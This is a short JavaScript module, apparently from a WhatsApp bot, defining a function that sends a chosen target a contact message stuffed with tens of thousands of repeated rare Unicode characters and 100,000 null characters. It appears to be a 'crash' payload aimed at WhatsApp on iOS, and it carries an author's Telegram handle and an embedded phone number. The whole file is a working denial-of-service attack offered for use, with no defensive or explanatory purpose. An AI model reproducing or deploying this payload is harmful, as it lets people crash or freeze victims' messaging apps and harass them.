'use strict';

async function iosCtt(foxspam, target) {
  const nulll = "" // تعريف بس عشان مايكسرش، من غير تغيير أي قيمة مستخدمة

  await foxspam.relayMessage(
    target,
    {
      contactMessage: {
        displayName:
          "🎭⃟༑⌁⃰Telegram: @AGGS9ཀ‌‌🐉" +
          "𑇂𑆵𑆴𑆿".repeat(10000),

        vcard: `BEGIN:VCARD
VERSION:3.0
N:;𑇂𑆵𑆴𑆿${"𑇂𑆵𑆴𑆿".repeat(10000)};;;
FN:𑇂𑆵𑆴𑆿${"𑇂𑆵𑆴𑆿".repeat(10000)}
NICKNAME:𑇂𑆵𑆴𑆿${"ᩫᩫ".repeat(4000)}
ORG:𑇂𑆵𑆴𑆿${"ᩫᩫ".repeat(4000)}
TITLE:𑇂𑆵𑆴𑆿${"ᩫᩫ".repeat(4000)}
item1.TEL;waid=6287873499996:+62 878-7349-9996
item1.X-ABLabel:Telepon
item2.EMAIL;type=INTERNET:𑇂𑆵𑆴𑆿${"ᩫᩫ".repeat(4000)}
item2.X-ABLabel:Kantor
item3.EMAIL;type=INTERNET:𑇂𑆵𑆴𑆿${"ᩫᩫ".repeat(4000)}
item3.X-ABLabel:Kantor
item4.EMAIL;type=INTERNET:𑇂𑆵𑆴𑆿${"ᩫᩫ".repeat(4000)}
item4.X-ABLabel:Pribadi
item5.ADR:;;𑇂𑆵𑆴𑆿${"ᩫᩫ".repeat(4000)};;;;
item5.X-ABADR:ac
item5.X-ABLabel:Rumah
X-YAHOO;type=KANTOR:𑇂𑆵𑆴𑆿${"ᩫᩫ".repeat(4000)}
PHOTO;${nulll}
X-WA-BIZ-NAME:𑇂𑆵𑆴𑆿${"ᩫᩫ".repeat(4000)}
END:VCARD`,

        contextInfo: {
          externalAdReply: {
            automatedGreetingMessageShown: true,
            automatedGreetingMessageCtaType: "\u0000".repeat(100000),
            greetingMessageBody: "𝐓𝐡𝐞𝐆𝐞𝐭𝐬𝐮𝐳𝐨𝐙𝐡𝐢𝐫𝐨⁉️"
          }
        }
      }
    },
    {
      participant: { jid: target }
    }
  )
}

module.exports = { iosCtt: iosCtt };
